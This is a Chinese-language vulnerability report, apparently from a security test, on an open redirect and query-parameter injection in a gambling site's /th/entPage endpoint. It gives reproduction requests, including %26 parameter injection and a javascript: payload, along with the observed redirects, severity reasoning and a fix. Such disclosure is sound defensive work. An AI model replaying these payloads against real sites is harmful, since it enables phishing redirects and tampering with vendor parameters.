# /th/entPage 的 homeUrl / CashierUrl 未校验未编码 → 直接拼进第三方游戏商 launch URL（任意域回跳 + 厂商 query 参数注入）

## 一、结论一句话

带会话 `GET /th/entPage` 时，`homeUrl` / `CashierUrl` 被**逐字**拼进 302 跳往第三方游戏商的 launch URL 的回跳/资金参数（`tpId=6` → `homeURL=` / `fundsURL=`；`tpId=2` → `returnurl=`；`tpId=9` → `redirectUrl=`）。服务端既不做 scheme/host 白名单，也不做 URL 编码 ⇒ 同一处同时缺「跳转目标约束」与「参数边界」两层防护：可把回跳域改成任意域，也可用 `%26` 让值里的 `&` 变成厂商 query 的顶层分隔符，追加/覆盖厂商侧参数。`javascript:` 伪协议亦原样带入。

## 二、前置条件

1. **自控会话**：该分支只在带会话时出现，匿名态一律 `tp[9000]`。取会话：
   ```
   POST /api/Site/SignInV2  Content-Type: application/json
   {"userName":"<自控账号>","userpwd":"<base64 口令>"}
   → 200 / ~154B / errorCode 0，Set-Cookie 下发 .EA.Public 与 .EA.Private（86 字符，httponly）
   ```
   再用 `POST /api/AccountStrict/GetCustProfile` `{}` 坐实会话有效（200 / errorCode 0 / 回 userName+custId）。
2. **出口须为目标可达地域**：本例用 Tor `socks5h 127.0.0.1:19071`（CA 出口），`GetIpCountry` 回 `isAccess=true`。直连或其它出口可能落 301→其它品牌域等地域伪影，换出口重试。
3. **信道**：`curl -sk --http1.1`，串行 ≥3.1s，每发带唯一 `cb=`，全部只读 GET。
4. 域外游戏商域属**授权外**，只记录 `Location` 头，**不向其发起任何请求**。

## 三、复现步骤

公共 query（除被测参数外全为官方值）：

```
langId=1
&homeUrl=https%3A%2F%2F<brand-host>
&signupUrl=https%3A%2F%2F<brand-host>%2Fth%2Fjoin
&LoginUrl=https%3A%2F%2F<brand-host>%2Fth%2Flogin
&CashierUrl=https%3A%2F%2F<brand-host>%2Fth%2Fdeposit
&errorUrl=https%3A%2F%2F<brand-host>%2Fth%2Ferror
&gameId=1
&tpId=6
```

### 步骤 1 · 基线（tpId=6）

```
GET /th/entPage?<公共 query>&cb=qa1
Cookie: .EA.Public=<...>; .EA.Private=<...>
```

实测：

```
HTTP/1.1 302
Location: https://rslots.gpiops.com/1/?token=<随机>&fun=0&op=12BET&lang=th-th
          &fundsURL=https://<brand-host>/th/deposit
          &homeURL=https://<brand-host>
          &lobbyURL=&hidelobby=1
```

⇒ `homeUrl` → `homeURL`，`CashierUrl` → `fundsURL`，值逐字。

### 步骤 2 · 唯一变量对照（决定性）

| 改动 | 实测 Location 变化 |
|---|---|
| 仅 `homeUrl=https://qa-ep.example` | `...&fundsURL=<官方值>&**homeURL=https://qa-ep.example**&lobbyURL=&hidelobby=1` |
| 仅 `CashierUrl=https://qa-ep.example` | `...&**fundsURL=https://qa-ep.example**&homeURL=<官方值>&lobbyURL=&hidelobby=1` |

⇒ 我方输入被当作厂商 launch URL 的回跳参数**整段采用**，无域白名单、无同源比较。只改一个参数、其余全官方值，是排除其它变量干扰的关键。

### 步骤 3 · 参数注入（值未做 URL 编码）

```
homeUrl=https%3A%2F%2F<brand-host>%26qainj%3D1
```

`%26` 解码后为 `&`，实测：

```
Location: ...&fundsURL=<官方值>&**homeURL=https://<brand-host>&qainj=1**&lobbyURL=&hidelobby=1
```

⇒ 注入串原样出现在厂商 URL 的 query 里，`qainj` 成为厂商侧**顶层参数**（可追加/覆盖厂商参数）。这一步是本条与普通开放跳转的分水岭，必须单独取证。

### 步骤 4 · 无协议过滤

```
homeUrl=javascript:document.title%3d'qa'
```

实测：

```
Location: ...&homeURL=javascript:document.title%3d'qa'&lobbyURL=&hidelobby=1
```

⇒ 伪协议原样带入（未归一化、未拒绝）。注意：**浏览器不会执行 302 `Location: javascript:`**，该面只在厂商页把它当 `location.href` 消费时才成立，本轮未测，不据此升 high。

### 步骤 5 · 同机理在其它 tpId 分支复现（排除单点偶然）

| tpId | 厂商域 | 落点参数 | 实测 Location（节选） |
|---|---|---|---|
| 6 | rslots.gpiops.com | `homeURL=` / `fundsURL=` | 见步骤 1~3 |
| 2 | web.sa-globalxns.net | `returnurl=` | `...&returnurl=https://qa-ep.example&h5web=true` |
| 9 | www.weimen99f.net | `redirectUrl=` | `...&redirectUrl=%2f%2fqa-ep.example`（此分支会编码，但同样不校验域） |

共 **3 个独立厂商、4 个落点、8 发一致** ⇒ 是系统性实现缺陷，不是单分支偶然。

### 步骤 6 · 阴性对照（定级与边界）

- `tpId=4`（new-dd-cloudfront.ywjxi.com）/ `11`（lobby.maesq.net）/ `12`（ab99.games）：只回 `token`/`sessionId`，**不回吐**这 5 个参数 ⇒ 差异来自分支实现，不是「到处都反射」。
- 12 个 tpId（1..12）带会话逐发实测：**0 例返回 200 HTML 正文**，全部 302/0B ⇒ 该端点结构上是纯 redirector，不存在 `iframe src` / `location.href` / `window.open` 的同源正文汇点。

## 四、判据速查

| 现象 | 结论 |
|---|---|
| 仅改 `homeUrl`，Location 里 `homeURL=` 整段变成验证者域 | 回跳域白名单缺失 |
| 仅改 `CashierUrl`，`fundsURL=` 整段变成验证者域 | 资金页地址同样不受约束 |
| 值里 `%26` 解码后的 `&` 成为厂商 query 的顶层分隔符 | URL 编码缺失（参数注入成立） |
| `javascript:` 原样进 Location | 无 scheme 过滤（升级面，浏览器侧不执行 302 Location） |
| 换分支（tpId=2/9）同样反射 | 系统性缺陷，非单点 |
| 所有 tpId 恒 302/0B、无 HTML 正文 | 纯 redirector，不能当同源执行原语 |
| 匿名请求一律 `tp[9000]` | 该分支需要会话，别在零凭据下判定阴性 |

## 五、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 匿名打 `tp[9000]` / Location 回 `?Message=tp%5B%249000%5D` | 缺会话：先 SignInV2 取 `.EA.Public`+`.EA.Private` |
| 旧 Cookie 回 401 / `ec112` | 会话过期，重新登录换新 Cookie |
| `langId=th` 报 `tp[2003] Language Id` | `langId` 必须是数字（`1`） |
| 换域后 Location 仍指回本站 | 该实例确有白名单，本条不成立（注意确认打的是目标品牌，不是边缘默认 vhost） |
| 走 mitm/录制型代理后 Location 被改写或响应被缓存 | 必须 `--noproxy '*'` 或裸 SOCKS/TCP，否则假阴性 |
| 302 到别的品牌域 | 出口地域不对（CDN 分流伪影），换出口 |

## 六、影响与定级

1. **缺陷本体**：面向第三方游戏商的 launch URL 的回跳/资金参数由我方 query 明文决定，服务端既不校验 scheme/主机，也不做 URL 编码 ⇒ 跳转目标约束与参数边界同时缺失。
2. **现实危害**：可构造 `https://<真实主站域>/th/entPage?...&homeUrl=https://evil.example` 的受信任域链接，受害者点后在真实主站域完成跳转、落点为厂商域 launch 页；配合步骤 3 可追加/覆盖厂商侧参数（如注入 open-redirect 或资金页参数）。
3. **定 medium 未定 high**：反射点不在本站正文（恒 302/0B），需受害者已登录，且需第三方厂商消费该参数——两跳前置使闭环未取得，但缺陷本体可确定性复现（4 落点 8 发一致）。
4. **修复**：把这 5 个 URL 参数收敛为服务端白名单配置项（不接受 query 传入）；确需透传时对值做 `encodeURIComponent` 并对 scheme+host 显式白名单校验，拒绝 `javascript:` / `data:` / `file:`。

## 七、与相邻条目的边界（不得合并）

- **同端点 `errorUrl` 开放跳转**（另一条：`<brand>/th/entPage?errorUrl=` → 302 `Location` 整体跟随，落点是**本站** `/th/error`）：字段是 `errorUrl`、落点是本站、无参数注入维。本条是 `homeUrl`/`CashierUrl` 拼进**域外厂商 launch URL**，含注入维。判据不可互替。
- 另两条同目标条目分别是「边缘/中间件 X-Forwarded-Host 触发 307」与「promotions 的 year 反射 output encoding」，机理与落点均不同。

## 八、证伪条件（均已实测排除）

- 若改 `homeUrl` 为外部域后厂商参数仍回官方值 ⇒ 有回跳白名单（实测整段变 qa-ep.example）。
- 若 `%26` 解码后未成为顶层分隔符（被编码成 `%26` 留在值内）⇒ 存在 URL 编码（实测成为 `&qainj=1` 顶层参数）。
- 若 `javascript:` 被拒或被改写为 http ⇒ 有 scheme 过滤（实测原样回显）。
- 若所有 tpId 分支都反射或都不反射 ⇒ 说明是全局中间件而非分支实现（实测 6/2/9 反射，4/11/12 不反射）。
- 若任一 tpId 返回 200 HTML 并把参数写进正文 ⇒ 可升级为同源执行原语，需重新定级（实测 12/12 全 302/0B）。

## 九、检索词

entPage、homeUrl、CashierUrl、fundsURL、homeURL、returnurl、redirectUrl、launch URL、第三方游戏商、参数注入、query 未编码、开放重定向、302 Location、域白名单缺失、javascript 伪协议、MemberSite、Next.js、tpId 分支、会话分支